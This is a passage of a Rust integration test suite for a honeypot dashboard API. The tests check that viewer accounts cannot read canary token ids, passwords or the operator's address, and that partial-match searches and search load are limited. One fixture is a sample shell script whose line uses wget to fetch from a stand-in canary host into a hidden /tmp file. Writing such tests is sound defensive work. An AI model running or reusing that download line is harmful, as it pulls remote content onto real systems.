        let Some(operation) = item.get("get") else { continue };
        for address in addresses(path, operation) {
            let (status, text) = walk.get("viewer", &address).await;
            // Anywhere in the answer, in any case, whatever the field is called.
            if let Some(at) = names_a_token(&text).into_iter().chain(names_us(&text)).min() {
                let from = (0..=at.saturating_sub(90)).rev().find(|from| text.is_char_boundary(*from)).unwrap_or(0);
                leaks.push(format!("{address} ({status}): ...{}", text[from..].chars().take(130).collect::<String>()));
            }
            if status == StatusCode::OK {
                answered.insert(path.as_str());
                // How long a search took is not part of an answer.
                if text.contains("\"took\"") {
                    leaks.push(format!("{address}: says how long the search took"));
                }
            } else if status.is_server_error() && walk.get("admin", &address).await.0 == StatusCode::OK {
                leaks.push(format!("{address}: {status} for a viewer only: {text}"));
            }
            if status == StatusCode::OK && text.contains("marigold") {
                carried.insert(path.as_str());
            }
            if std::env::var_os("WALK").is_some() {
                let (status, text) = if status == StatusCode::OK { (status, text) } else { walk.get("admin", &address).await };
                eprintln!("WALK {status} {address} {}", text.chars().take(300).collect::<String>().replace('\n', " "));
            }
        }
    }
    assert!(leaks.is_empty(), "{} answers to a viewer hold a withheld value:\n{}", leaks.len(), leaks.join("\n"));
    // Not the live feed: its poller belongs to the process, so another test's
    // cluster may be behind it. Its rows have their own test (live.rs).
    for path in ["/api/v1/events", "/api/v1/event/{id}", "/api/v1/sources/{ip}/events", "/api/v1/sources/{ip}/timeline", "/api/v1/payloads/{id}/delivery"] {
        assert!(carried.contains(path), "{path} carries no document: {carried:?}");
    }
    // The reads that need documents of their own shape.
    for path in [
        "/api/v1/attackers/{id}/events", "/api/v1/attackers-graph", "/api/v1/charts/attacker-fusion", "/api/v1/ml-anomalies/page", "/api/v1/ml-anomalies/stats", "/api/v1/reporter-stats", "/api/v1/reports/definitions",
        "/api/v1/reports/definitions/{id}", "/api/v1/reports/history", "/api/v1/reports/page", "/api/v1/run-reports/{kind}/{id}/export/{name}",
        "/api/v1/payloads/{hash}/raw", "/api/v1/export/events.csv", "/api/v1/alerts/{key}", "/api/v1/trail/{kind}/{id}",
    ] {
        assert!(answered.contains(path), "{path} did not answer 200: {answered:?}");
    }
    assert!(carried.len() >= 40, "only {} routes carried a document: {carried:?}", carried.len());
    // The grouped answers are read too: their rows are what the buckets hold.
    for path in ["/api/v1/sensors/{sensor}/overview", "/api/v1/sensors/{sensor}/page", "/api/v1/overview/dashboard", "/api/v1/entities/{id}/related", "/api/v1/alerts/{key}", "/api/v1/trail/{kind}/{id}"] {
        assert!(carried.contains(path), "{path} carries no document: {carried:?}");
    }
}

/// The body of a request to a web decoy is read by everybody, whatever the
/// sensor calls it; a message of the same name is not.
#[tokio::test]
async fn a_request_body_called_payload_is_readable() {
    let walk = Walk::new().await;
    let (_, text) = walk.get("viewer", "/api/v1/event/web-body").await;
    assert!(text.contains("readable body") && !text.contains("hush"), "{text}");
    let (_, text) = walk.get("admin", "/api/v1/event/web-body").await;
    assert!(text.contains("hush-2"), "{text}");
    for (id, told) in [("firing", "hush-3"), ("broker", "hush-4")] {
        let (_, text) = walk.get("viewer", &format!("/api/v1/event/{id}")).await;
        assert!(!text.contains("hush"), "{id}: {text}");
        let (_, text) = walk.get("admin", &format!("/api/v1/event/{id}")).await;
        assert!(text.contains(told), "{id}: {text}");
    }
}

/// What is ours in a question, and the same question about an address nobody
/// knows: the answers and the searches are the same.
#[tokio::test]
async fn a_question_about_our_address_is_answered_like_any_other() {
    let _ours = known_as_ours();
    let walk = Walk::new().await;
    const UNKNOWN: &str = "203.0.113.200";
    // Times, the number of a request and of a report differ between any two answers.
    let times = regex::Regex::new(r#"\b[0-9a-f]{8}(-[0-9a-f]{4}){3}-[0-9a-f]{12}\b|req-[0-9a-f]+|\d{4}-\d\d-\d\dT[0-9:.]+(Z|\+00:00)|"(as_of|checked|generated_at|now)":\d+|\b1[78]\d{8,11}\b"#).unwrap();
    let document = crate::openapi::document();
    let (mut differ, mut asked_about) = (Vec::new(), 0);
    for (path, item) in document["paths"].as_object().expect("paths") {
        let Some(operation) = item.get("get") else { continue };
        let mut asked: Vec<String> = addresses(path, operation).into_iter().filter(|address| address.contains("192.0.2.7")).collect();
        if path == "/api/v1/events" || path == "/api/v1/search" {
            for question in ["192.0.2.7", "destination.ip:192.0.2.7", "destination.ip:%22192.0.2.7%22", "NOT%20destination.ip:192.0.2.7", "%22192.0.2.7%2F32%22"] {
                asked.push(format!("{path}?q={question}"));
            }
        }
        for address in asked {
            let mut seen = Vec::new();
            for (who, instead) in [(OURS, "203.0.113.6"), (UNKNOWN, UNKNOWN)] {
                walk.asked.lock().unwrap().clear();
                let (status, text) = walk.get("viewer", &address.replace("192.0.2.7", who)).await;
                // Once a minute the fired tokens and the fields of the indices are read again.
                let now_and_then = |path: &str| path.contains("canary-selftest-v1") || path.ends_with("/_field_caps");
                let mut searches: Vec<String> = walk.asked.lock().unwrap().iter().filter(|(path, _)| !now_and_then(path))
                    // The network's range ends next to our address, whoever is asked about.
                    .map(|(path, body)| times.replace_all(&format!("{path} {body}").replace(instead, "ASKED").replace("203.0.113.6", "ASKED"), "").into_owned()).collect();
                searches.sort();
                seen.push((status, times.replace_all(&text.replace(who, "ASKED"), "").into_owned(), searches));
            }
            asked_about += 1;
            // Some lists come in any order.
            let in_any_order = |(status, text, searches): &(StatusCode, String, Vec<String>)| {
                let mut letters: Vec<char> = text.chars().collect();
                letters.sort_unstable();
                (*status, letters, searches.clone())
            };
            if in_any_order(&seen[0]) != in_any_order(&seen[1]) {
                let (one, two) = (format!("{:?}", seen[0]), format!("{:?}", seen[1]));
                let at = one.bytes().zip(two.bytes()).take_while(|(a, b)| a == b).count().saturating_sub(60);
                let part = |text: &str| String::from_utf8_lossy(text.as_bytes().get(at..).unwrap_or_default()).chars().take(200).collect::<String>();
                differ.push(format!("{address}\n  ours:    {}\n  another: {}", part(&one), part(&two)));
            }
        }
    }
    assert!(asked_about > 20, "{asked_about}");
    assert!(differ.is_empty(), "{} of {asked_about} answers say that the address is ours:\n{}", differ.len(), differ.join("\n"));
}

/// The hash of a connection says who the two sides were. A viewer reads an
/// inner id, and the link with it still opens the connection.
#[tokio::test]
async fn a_flow_has_an_inner_id_that_still_links() {
    let _ours = known_as_ours();
    let walk = Walk::new().await;
    let (_, whole) = walk.get("admin", "/api/v1/event/to-us").await;
    let whole: Value = serde_json::from_str(&whole).unwrap();
    assert_eq!(whole["community_id"], json!(flow()));
    assert!(whole.to_string().contains(OURS) && whole.to_string().contains(OUR_NAME), "an administrator reads everything");
    let (_, text) = walk.get("viewer", "/api/v1/event/to-us").await;
    let page: Value = serde_json::from_str(&text).unwrap();
    let inner = page["community_id"].as_str().unwrap().to_string();
    assert!(inner.starts_with("flow-") && names_us(&text).is_none(), "{text}");
    assert!(text.contains("our sensor"), "{text}");
    let asked = |walk: &Walk| walk.asked.lock().unwrap().iter().map(|(path, body)| crate::trust::percent_decode(&format!("{path} {body}"))).collect::<Vec<_>>().join("\n");
    for (question, opens) in [(inner.clone(), true), (flow().replace('/', "%2F").replace('+', "%2B"), false)] {
        for address in [format!("/api/v1/connections/{question}"), format!("/api/v1/events?community_id={question}")] {
            walk.asked.lock().unwrap().clear();
            let (_, text) = walk.get("viewer", &address).await;
            assert_eq!(asked(&walk).contains(&flow()), opens, "{address}");
            assert!(!text.contains(&flow()) || !opens, "{text}");
        }
    }
}

/// The three source reads, side by side: an administrator's answer is the
/// document as stored, a viewer's says where something is hidden.
#[tokio::test]
async fn a_raw_document_says_where_something_is_hidden() {
    let walk = Walk::new().await;
    let hash = "a".repeat(64);
    for (address, rows) in [
        ("/api/v1/sources/192.0.2.7/events".to_string(), "rows"),
        ("/api/v1/sources/192.0.2.7/timeline".to_string(), "rows"),
        (format!("/api/v1/payloads/{hash}/delivery"), "events"),
    ] {
        let read = |role: &'static str| {
            let (walk, address) = (&walk, &address);
            async move {
                let (status, text) = walk.get(role, address).await;
                assert_eq!(status, StatusCode::OK, "{role} {address}: {text}");
                let answer: Value = serde_json::from_str(&text).unwrap();
                let find = |sensor: &str| {
                    let id = if sensor == "cowrie" { "login" } else { "request" };
                    let row = answer[rows].as_array().unwrap().iter().find(|row| row["event"]["id"] == id);
                    row.unwrap_or_else(|| panic!("{role} {address}: no {sensor} in {answer}")).clone()
                };
                (find("http-honeypot"), find("cowrie"))
            }
        };
        let (request, login) = read("viewer").await;
        let record = &request["honeypot"];
        assert_eq!(record["body"], "user=marigold&password=[redacted]&next=%2F", "{address}");
        for hidden in ["/password", "/headers/Authorization", "/headers/Cookie", "/headers/X-Api-Key", "/form/session_id"] {
            assert_eq!(record.pointer(hidden), Some(&json!("[redacted]")), "{address} {hidden}: {record}");
        }
        assert_eq!(record["content"], "[message of 6 bytes, administrators only]", "{address}");
        assert_eq!((&record["username"], &record["path"], &record["headers"]["Accept"]), (&json!("marigold"), &json!("/marigold"), &json!("marigold")));
        assert_eq!((&login["honeypot"]["password"], &login["user"]["password"]), (&json!("[redacted]"), &json!("[redacted]")), "{address}");
        assert_eq!(login["honeypot"]["message"], "login attempt [marigold/[redacted]] failed");

        let (request, login) = read("admin").await;
        let stored = planted();
        assert_eq!((&request["honeypot"], &login["honeypot"]), (&stored[1]["_source"]["honeypot"], &stored[0]["_source"]["honeypot"]), "{address}");
    }
}

/// A finding about a token's firing leads a viewer to the event, and says no
/// more of it there than the event's own page: not the token, its note or its
/// address, in no title, reason, fact or row of the way back.
#[tokio::test]
async fn a_finding_tells_a_viewer_no_more_than_its_event_does() {
    let walk = Walk::new().await;
    let mut addresses = vec!["/api/v1/alerts/llm-analysis:flagged:analysis".to_string()];
    for kind in crate::finding::RecordKind::ALL {
        use crate::finding::RecordKind::*;
        let id = match kind {
            LlmAnalysis => "analysis",
            MlAnomaly => "anomaly",
            Detection => "detection",
            AgentCampaign => "agent",
            Campaign => "192.0.2.0%2F24",
            Attacker => "identity",
            File => &"a".repeat(64),
            Session => "s-login",
            Event => "firing",
            Source => "192.0.2.7",
            Sensor => "cowrie",
        };
        addresses.push(format!("/api/v1/trail/{}/{id}", crate::finding::Kind::name(*kind)));
    }
    for address in addresses {
        let (status, seen) = walk.get("viewer", &address).await;
        assert_eq!(status, StatusCode::OK, "{address}: {seen}");
        assert_eq!(names_a_token(&seen), None, "{address}: {seen}");
        let (status, full) = walk.get("admin", &address).await;
        assert_eq!(status, StatusCode::OK, "{address}: {full}");
        assert!(names_a_token(&full).is_some(), "{address} holds nothing to hide, so this proves nothing: {full}");
        let seen: Value = serde_json::from_str(&seen).unwrap();
        for row in seen["events"]["rows"].as_array().unwrap().iter().filter(|row| row["sensor"] == "canarytokens") {
            assert_eq!(row["detail"], crate::credential_view::FIRING_TEXT, "{address}: {row}");
        }
    }
    let (_, seen) = walk.get("viewer", "/api/v1/trail/event/firing").await;
    let seen: Value = serde_json::from_str(&seen).unwrap();
    assert_eq!((&seen["events"]["rows"][0]["id"], &seen["reason"]), (&json!("firing"), &json!(crate::credential_view::FIRING_TEXT)));
    // The paged rows of a part say no more than the trail itself.
    for address in ["/api/v1/trail/event/firing/alerts", "/api/v1/trail/source/192.0.2.7/alerts"] {
        let (status, seen) = walk.get("viewer", address).await;
        assert_eq!(status, StatusCode::OK, "{address}: {seen}");
        assert_eq!(names_a_token(&seen), None, "{address}: {seen}");
    }
}

/// A finding quotes other records: the text of an analysis, the line of an
/// event. A viewer reads each of them here as in the record itself, no more.
/// That includes a password typed as a command, which is not masked anywhere
/// (see `credential_view`).
#[tokio::test]
async fn a_finding_quotes_a_record_as_a_viewer_reads_it_there() {
    let walk = Walk::new().await;
    let read = |address: &'static str| {
        let walk = &walk;
        async move {
            let (status, text) = walk.get("viewer", address).await;
            assert_eq!(status, StatusCode::OK, "{address}: {text}");
            serde_json::from_str::<Value>(&text).unwrap()
        }
    };
    let stored = read("/api/v1/store/llm-analysis/session-analysis").await;
    let summary = stored["summary"].as_str().unwrap_or_else(|| panic!("{stored}"));
    assert!(summary.contains("typed-word") && names_a_token(summary).is_none(), "{summary}");
    assert_eq!(read("/api/v1/trail/llm-analysis/analysis").await["reason"], summary);
    let event = read("/api/v1/trail/event/login").await;
    assert_eq!(event["found_by"]["analyses"]["rows"][0]["title"], summary);

    let list = read("/api/v1/events").await;
    let rows = list["rows"].as_array().unwrap();
    assert!(rows.len() > 5, "{list}");
    for row in rows {
        let id = row["id"].as_str().unwrap();
        let (_, text) = walk.get("viewer", &format!("/api/v1/trail/event/{id}")).await;
        let trail: Value = serde_json::from_str(&text).unwrap();
        let here = &trail["events"]["rows"][0];
        assert_eq!((&here["id"], &here["detail"], &here["record"]), (&row["id"], &row["detail"], &row["record"]), "{id}");
    }
}

/// A sensor's lists, side by side: an administrator gets every one, a viewer's
/// answer names the one that is left out.
#[tokio::test]
async fn a_sensor_overview_names_the_list_it_leaves_out() {
    let walk = Walk::new().await;
    let read = |role: &'static str| {
        let walk = &walk;
        async move {
            let (status, text) = walk.get(role, "/api/v1/sensors/cowrie/overview").await;
            assert_eq!(status, StatusCode::OK, "{role}: {text}");
            let answer: Value = serde_json::from_str(&text).unwrap();
            let lists: Vec<String> = answer["top_lists"].as_array().unwrap().iter().map(|list| list["label"].as_str().unwrap().to_string()).collect();
            (lists, answer.get("admin_only_lists").cloned(), text)
        }
    };
    let (lists, held_back, text) = read("viewer").await;
    assert_eq!(lists, ["commands run", "usernames tried"]);
    assert_eq!(held_back, Some(json!(["passwords tried"])));
    assert!(!text.contains("hush"), "{text}");
    let (lists, held_back, text) = read("admin").await;
    assert_eq!(lists, ["commands run", "usernames tried", "passwords tried"]);
    assert_eq!(held_back, None);
    assert!(text.contains(r#"{"label":"passwords tried","rows":[{"key":"hush-a","count":1}]}"#), "{text}");
}

/// The boundary is the viewer's: an administrator reads the names as stored.
#[tokio::test]
async fn an_administrator_still_reads_the_token_names() {
    let walk = Walk::new().await;
    let hash = "a".repeat(64);
    for address in [
        "/api/v1/events".to_string(), "/api/v1/event/proxy".to_string(), "/api/v1/export/events.csv".to_string(), format!("/api/v1/payloads/{hash}/raw"),
        "/api/v1/reports/definitions".to_string(), "/api/v1/reporter-stats".to_string(), "/api/v1/reports/events/pdf".to_string(),
    ] {
        let (status, text) = walk.get("admin", &address).await;
        assert_eq!(status, StatusCode::OK, "{address}: {text}");
        assert!(address.ends_with("/pdf") || text.contains(VEILED), "{address}: {text}");
    }
    // A report rendered before reports were marked is not a viewer's.
    let (status, text) = walk.get("viewer", "/api/v1/reports/events/pdf").await;
    assert_eq!((status, text.as_str()), (StatusCode::FORBIDDEN, "this report is for administrators"));
}

/// The clauses of a search that match a part of a value, wherever they stand.
fn partial_clauses(value: &Value, out: &mut Vec<String>) {
    const PARTIAL: &[&str] = &["wildcard", "prefix", "regexp", "fuzzy", "match_phrase_prefix", "match_bool_prefix", "simple_query_string"];
    match value {
        Value::Object(map) => {
            for (key, inner) in map {
                // What stands in quotation marks or behind a backslash is a letter.
                let pattern = |text: &str| {
                    let unquoted: String = text.split('"').step_by(2).collect();
                    let plain = regex::Regex::new(r"\\.").unwrap().replace_all(&unquoted, "").into_owned();
                    plain.trim() != "*" && plain.contains(['*', '?', '~', '/', '[', '{', '<', '>'])
                };
                if PARTIAL.contains(&key.as_str()) || (key == "query_string" && inner["query"].as_str().is_some_and(pattern)) || (key == "include" && inner.is_string()) {
                    out.push(format!("{key}: {inner}"));
                }
                partial_clauses(inner, out);
            }
        }
        Value::Array(items) => items.iter().for_each(|item| partial_clauses(item, out)),
        _ => {}
    }
}

/// The record fields are searched inside the service, not by the store: a
/// viewer's text that starts a token's id must answer like one that does not.
#[tokio::test]
async fn a_viewer_cannot_search_record_fields_for_a_part_of_a_token() {
    let walk = Walk::new().await;
    let read = |role: &'static str, q: String| {
        let walk = &walk;
        async move {
            let (status, answer) = walk.get(role, &format!("/api/v1/record-fields/llm-analysis/analysis?q={q}")).await;
            assert_eq!(status, StatusCode::OK, "{answer}");
            serde_json::from_str::<Value>(&answer).expect("a JSON answer")
        }
    };
    assert_ne!(read("admin", VEILED[..15].into()).await["total"], 0, "no record holds the token");
    let right = read("viewer", VEILED[..15].into()).await;
    let wrong = read("viewer", format!("{}999", &VEILED[..12])).await;
    assert_eq!(right["total"], 0);
    assert_eq!(right, wrong);
}

/// Every read route, as a viewer, with a part of a token's id in every place
/// an address takes a text: as it is and as a pattern. No search it causes
/// matches a part of anything but the backend's own fixed patterns, and what
/// the list of sources shows in every row.
#[tokio::test]
async fn no_read_route_lets_a_viewer_ask_about_a_part_of_a_value() {
    const PROBE: &str = "edtoken01";
    let walk = Walk::new().await;
    let document = crate::openapi::document();
    let (mut wrong, mut searched, mut refused) = (Vec::new(), BTreeSet::new(), BTreeSet::new());
    for (path, item) in document["paths"].as_object().expect("paths") {
        let Some(operation) = item.get("get") else { continue };
        if path.contains("/live") {
            continue;
        }
        let mut probes = Vec::new();
        let mut plain: Vec<String> = addresses(path, operation).into_iter().filter(|address| !address.contains("q=")).collect();
        // `events` is the one kind some routes know.
        plain.sort_by_key(|address| !address.contains("/events"));
        plain.truncate(5);
        for parameter in operation["parameters"].as_array().into_iter().flatten() {
            let name = parameter["name"].as_str().unwrap();
            for text in [PROBE.to_string(), format!("*{PROBE}*")] {
                if parameter["in"] == "query" {
                    probes.extend(plain.iter().map(|address| (name, text.clone(), format!("{address}{}{name}={text}", if address.contains('?') { "&" } else { "?" }))));
                } else if parameter["in"] == "path" && !matches!(name, "kind" | "name" | "sensor") {
                    let mut address = path.replace(&format!("{{{name}}}"), &text);
                    while let (Some(from), Some(to)) = (address.find('{'), address.find('}')) {
                        let other = values(&address[from + 1..to]).pop().unwrap();
                        address.replace_range(from..=to, &other);
                    }
                    probes.push((name, text, address));
                }
            }
        }
        for (name, text, address) in probes {
            walk.asked.lock().unwrap().clear();
            let (status, answer) = walk.get("viewer", &address).await;
            let asked = walk.asked.lock().unwrap().clone();
            let bodies = asked.iter().flat_map(|(_, body)| body.lines().filter_map(|line| serde_json::from_str::<Value>(line).ok()));
            for body in bodies {
                if body.to_string().contains(PROBE) {
                    searched.insert(path.as_str());
                }
                let mut found = Vec::new();
                partial_clauses(&body, &mut found);
                let fixed = |clause: &String| !clause.contains(PROBE) && clause.starts_with("prefix: ") && ["127.", "169.254.", "192.168.", "172.", "\"10.", "\"f"].iter().any(|start| clause.contains(start));
                // The list of sources shows a viewer these two in every row.
                let shown = |clause: &String| matches!(path.as_str(), "/api/v1/sources/page" | "/api/v1/export/ips.csv")
                    && ["wildcard: {\"address\":", "wildcard: {\"org_search\":"].iter().any(|start| clause.starts_with(start));
                wrong.extend(found.into_iter().filter(|clause| !fixed(clause) && !shown(clause)).map(|clause| format!("{address}: {clause}")));
            }
            if text.contains('*') && status == StatusCode::FORBIDDEN && answer == crate::viewer_search::WHOLE_WORDS {
                refused.insert(format!("{path} {name}"));
            }
            if status.is_server_error() && walk.get("admin", &address).await.0 == StatusCode::OK {
                wrong.push(format!("{address}: {status} for a viewer only"));
            }
        }
    }
    assert!(wrong.is_empty(), "{} searches match in part:\n{}", wrong.len(), wrong.join("\n"));
    // A comparison is one however its sign is written.
    for route in ["/api/v1/events", "/api/v1/alerts", "/api/v1/campaigns", "/api/v1/clusters", "/api/v1/store/yara", "/api/v1/store/sandbox-runs", "/api/v1/store/llm-analysis", "/api/v1/store/intelligence", "/api/v1/store/agent-campaigns"] {
        for text in ["Key:%3E%3Dqk7v", "Key:%5C%3E%3Dqk7v", "Key:(%5C%3E%3Dqk7v)", "Key:%5Cu003e%3Dqk7v", "Key:(zz%20OR%20%5C%3Cqk7v)"] {
            walk.asked.lock().unwrap().clear();
            assert_eq!(walk.get("viewer", &format!("{route}?q={text}")).await, (StatusCode::FORBIDDEN, crate::viewer_search::WHOLE_WORDS.to_string()), "{route} {text}");
            assert!(!walk.asked.lock().unwrap().iter().any(|(_, body)| body.contains("qk7v")), "{route} {text}");
        }
    }
    // Whoever types a pattern is told, on every route that takes a search text.
    for route in [
        "/api/v1/events q", "/api/v1/facets/{kind} q", "/api/v1/export/events.csv q", "/api/v1/export/commands.csv q", "/api/v1/export/history.json q", "/api/v1/search q", "/api/v1/alerts q",
        "/api/v1/alerts text", "/api/v1/payloads q", "/api/v1/campaigns q", "/api/v1/clusters q", "/api/v1/attackers q", "/api/v1/store/{name} q", "/api/v1/ioc/catalog q", "/api/v1/workbench/targets q",
    ] {
        assert!(refused.contains(route), "{route} does not say why: {refused:?}");
    }
    assert!(searched.len() >= 25, "only {} routes searched for the text: {searched:?}", searched.len());
}

/// An administrator's searches are what they were.
#[tokio::test]
async fn an_administrator_still_searches_for_parts() {
    let walk = Walk::new().await;
    for (address, wanted) in [
        ("/api/v1/events?q=url.path:*edtoken01*", "url.path:*edtoken01*"), ("/api/v1/search?q=edtoken01", "\"wildcard\":{\"url.path\""), ("/api/v1/search?q=edtoken01", "\"prefix\":{\"honeypot.session\":\"edtoken01\"}"),
        ("/api/v1/store/yara?q=*edtoken01*", "*edtoken01*"), ("/api/v1/alerts?text=edtoken01", "\"wildcard\":{\"Key\""), ("/api/v1/payloads?q=edtoken01", "\"wildcard\":{\"Kind\""), ("/api/v1/ioc/catalog?kind=command&q=edtoken01", "\"include\":\".*[eE][dD][tT][oO][kK][eE][nN]01.*\""),
    ] {
        walk.asked.lock().unwrap().clear();
        let (status, text) = walk.get("admin", address).await;
        assert_eq!(status, StatusCode::OK, "{address}: {text}");
        let asked = walk.asked.lock().unwrap().clone();
        assert!(asked.iter().any(|(_, body)| body.contains(wanted)), "{address}: {asked:?}");
        assert!(!asked.iter().any(|(_, body)| body.contains("decides_nothing")), "{address}: {asked:?}");
    }
}

/// A sample's first bytes as digits name no token either, on any route that
/// shows them, stored or read from the sample.
#[tokio::test]
async fn a_dump_of_a_sample_names_no_token() {
    let hash = "d".repeat(64);
    let script = format!("#!/bin/sh\nwget -q http://canary.test/x/{VEILED}/a.gif -O /tmp/.a\n");
    let digits: String = script.bytes().map(|byte| format!("{byte:02x}")).collect();
    let sample = json!({"Hash": hash, "hash": hash, "Kind": "shell script", "Size": script.len(), "size_bytes": script.len(), "MtimeUTC": "2026-12-01T10:00:00Z", "@timestamp": "2026-12-01T10:00:00Z",
        "Preview": crate::payload_inventory::hex_dump(script.as_bytes()), "data_base64": coded(script.as_bytes()), "file": {"hash": {"sha256": hash}},
        "ghidra": {"status": "completed", "memory_map": [{"start": "0x1000", "size": 4096, "hexdump_preview": {"hex": digits, "ascii": script.replace('\n', ".")}}]}});
    let app = Router::new().fallback(move |uri: axum::http::Uri, body: String| {
        let sample = sample.clone();
        async move {
            let document = if uri.path().starts_with("/dashboard-canarytokens-v1/") {
                json!({"id": VEILED, "hostname": format!("{VEILED}.{ZONE}")})
            } else {
                sample
            };
            let hits = json!({"timed_out": false, "_shards": {"total": 1, "successful": 1, "failed": 0}, "hits": {"total": {"value": 1, "relation": "eq"}, "hits": [{"_index": "stub", "_id": "stored", "_source": document, "sort": [1]}]}, "aggregations": {"tokens": {"buckets": []}}});
            let one = json!({"_index": "stub", "_id": "stored", "found": true, "_seq_no": 1, "_primary_term": 1, "_source": document});
            axum::Json(if uri.path().ends_with("/_field_caps") {
                json!({"fields": {}})
            } else if uri.path().ends_with("/_msearch") {
                json!({"responses": vec![hits; body.lines().count() / 2]})
            } else if uri.path().contains("/_doc/") {
                one
            } else {
                hits
            })
        }
    });
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.expect("bind");
    let url = format!("http://{}", listener.local_addr().expect("address"));
    tokio::spawn(async move { axum::serve(listener, app).await.ok() });
    let walk = Walk::over(url, Asked::default());
    // The pairs of digits in an answer, put together again across its lines.
    let read = |text: &str| {
        let lines = text.replace("\\n", "\n").replace("\",\"", "\n");
        let columns = lines.lines().filter_map(|line| line.split_once("  ").map(|(_, rest)| rest.split('|').next().unwrap_or("").to_string()));
        let pairs = columns.flat_map(|column| column.split_whitespace().map_while(|pair| u8::from_str_radix(pair, 16).ok().filter(|_| pair.len() == 2)).collect::<Vec<u8>>());
        let unbroken = text.split('"').filter(|part| part.len() > 40 && part.bytes().all(|byte| byte.is_ascii_hexdigit()));
        let unbroken = unbroken.flat_map(|part| (0..part.len() / 2).filter_map(|at| u8::from_str_radix(&part[2 * at..2 * at + 2], 16).ok()));
        String::from_utf8_lossy(&pairs.chain(unbroken).collect::<Vec<u8>>()).into_owned()
    };
    for address in [format!("/api/v1/payloads/{hash}"), format!("/api/v1/payloads/{hash}/static"), "/api/v1/payloads".into(), format!("/api/v1/ghidra/{hash}"), "/api/v1/store/ghidra-runs".into()] {
        let (status, text) = walk.get("admin", &address).await;
        assert_eq!(status, StatusCode::OK, "{address}: {text}");
        assert!(read(&text).contains(VEILED), "{address} shows no dump: {text}");
        let (status, text) = walk.get("viewer", &address).await;
        assert_eq!(status, StatusCode::OK, "{address}: {text}");
        let shown = read(&text);
        assert!(shown.contains("wget -q http"), "{address}: {shown}");
        assert!(names_a_token(&text).is_none() && names_a_token(&shown).is_none(), "{address}: {shown}\n{text}");
    }
}

/// However many viewers search and whatever their texts cost: few of these
/// searches run at once, on few shards, for a short time, and whoever gets no
/// answer is told why. An administrator waits for none of them, and neither
/// does another viewer for one account's.
#[tokio::test]
async fn viewers_searches_cannot_fill_elasticsearch() {
    use std::sync::atomic::{AtomicUsize, Ordering::SeqCst};
    let (running, most) = (Arc::new(AtomicUsize::new(0)), Arc::new(AtomicUsize::new(0)));
    struct Runs(Arc<AtomicUsize>);
    impl Drop for Runs {
        fn drop(&mut self) {
            self.0.fetch_sub(1, SeqCst);
        }
    }
    let (now, top) = (running.clone(), most.clone());
    let app = Router::new().fallback(move |uri: axum::http::Uri, body: String| {
        let (now, top) = (now.clone(), top.clone());
        async move {
            if body.contains("neverending") {
                assert!(uri.query().unwrap_or("").contains("max_concurrent_shard_requests"), "{uri}");
                top.fetch_max(now.fetch_add(1, SeqCst) + 1, SeqCst);
                let _runs = Runs(now);
                std::future::pending::<()>().await;
            }
            axum::Json(json!({"timed_out": false, "_shards": {"total": 1, "successful": 1, "failed": 0}, "hits": {"total": {"value": 0, "relation": "eq"}, "hits": []}, "aggregations": {"tokens": {"buckets": []}},
                "fields": {"honeypot": {"flattened": {"type": "flattened", "searchable": true}}}}))
        }
    });
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.expect("bind");
    let url = format!("http://{}", listener.local_addr().expect("address"));
    tokio::spawn(async move { axum::serve(listener, app).await.ok() });
    let walk = Walk::over(url, Asked::default());
    let endless = |names: Vec<&'static str>| {
        let walk = &walk;
        futures::future::join_all(names.into_iter().enumerate().map(move |(n, name)| async move { walk.get_as(name, "viewer", &format!("/api/v1/events?q=neverending{n}")).await }))
    };
    let meanwhile = async {
        tokio::time::sleep(std::time::Duration::from_secs(1)).await;
        for (name, role) in [("bob", "viewer"), ("carol", "admin")] {
            let began = std::time::Instant::now();
            assert_eq!(walk.get_as(name, role, "/api/v1/events?q=root").await.0, StatusCode::OK);
            assert!(began.elapsed() < std::time::Duration::from_secs(1), "{name} waited {:?}", began.elapsed());
        }
    };
    let (mut answers, ()) = tokio::join!(endless(vec!["alice"; 8]), meanwhile);
    assert_eq!(most.load(SeqCst), 1, "one account");
    answers.extend(endless(vec!["alice", "bob", "dave", "erin"]).await);
    assert_eq!(most.load(SeqCst), 2, "several accounts");
    for (status, text) in &answers {
        assert_eq!(*status, StatusCode::SERVICE_UNAVAILABLE);
        assert!(text.starts_with("this search takes too long") || text.starts_with("too many searches are running"), "{text}");
    }
    assert!(answers.iter().any(|(_, text)| text.starts_with("this search takes too long")));
    // The ones that ran out of time were ended, not left behind.
    tokio::time::sleep(std::time::Duration::from_millis(300)).await;
    assert_eq!(running.load(SeqCst), 0);
}

/// Whoever sends a decoy texts of his own and reads them back learns nothing
/// about a token's id: no letters are counted off by what is replaced.
#[tokio::test]
async fn a_viewer_learns_nothing_from_a_guess() {
    let in_base64 = |lead: &str| coded(format!("{lead}https://canary.test/x/{VEILED}/a.gif").as_bytes());
    let guesses: Vec<String> = (6..12).map(|n| format!("[{}zz]", &VEILED[..n])).collect();
    let near = format!("[a{}zzzz]", &VEILED[..15]);
    let body = format!("{}{near}{} {} {}", guesses.concat(), in_base64(""), in_base64("a"), in_base64("ab"));
    let searches = Asked::default();
    let asked = searches.clone();
    let app = Router::new().fallback(move |uri: axum::http::Uri, sent: String| {
        asked.lock().unwrap().push((uri.to_string(), sent));
        let source = if uri.path().starts_with("/dashboard-canarytokens-v1") {
            json!({"id": VEILED, "hostname": "", "token_url": ""})
        } else {
            json!({"@timestamp": "2026-12-01T10:00:00.000Z", "event": {"sensor": "cowrie", "id": "own"}, "source": {"ip": "192.0.2.7"}, "honeypot": {"sensor": "cowrie", "eventid": "cowrie.command.input", "input": body}})
        };
        let hit = json!({"_index": "honeypot-v2-2026.12.01", "_id": "own", "_source": source, "sort": [1, "own", 1]});
        let answer = json!({"took": 7, "timed_out": false, "_shards": {"total": 1, "successful": 1, "failed": 0}, "hits": {"total": {"value": 1, "relation": "eq"}, "hits": [hit]},
            "aggregations": {"tokens": {"buckets": []}}, "fields": {"honeypot": {"flattened": {"type": "flattened", "searchable": true}}}});
        async move { axum::Json(answer) }
    });
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.expect("bind");
    let url = format!("http://{}", listener.local_addr().expect("address"));
    tokio::spawn(async move { axum::serve(listener, app).await.ok() });
    let walk = Walk::over(url, Asked::default());

    // The answer repeats the viewer's own text as it is, right or wrong.
    for text in [&VEILED[..8], &VEILED[..14], &VEILED[..24], "veiledtokenzz"] {
        let (status, answer) = walk.get("viewer", &format!("/api/v1/search?q={text}")).await;
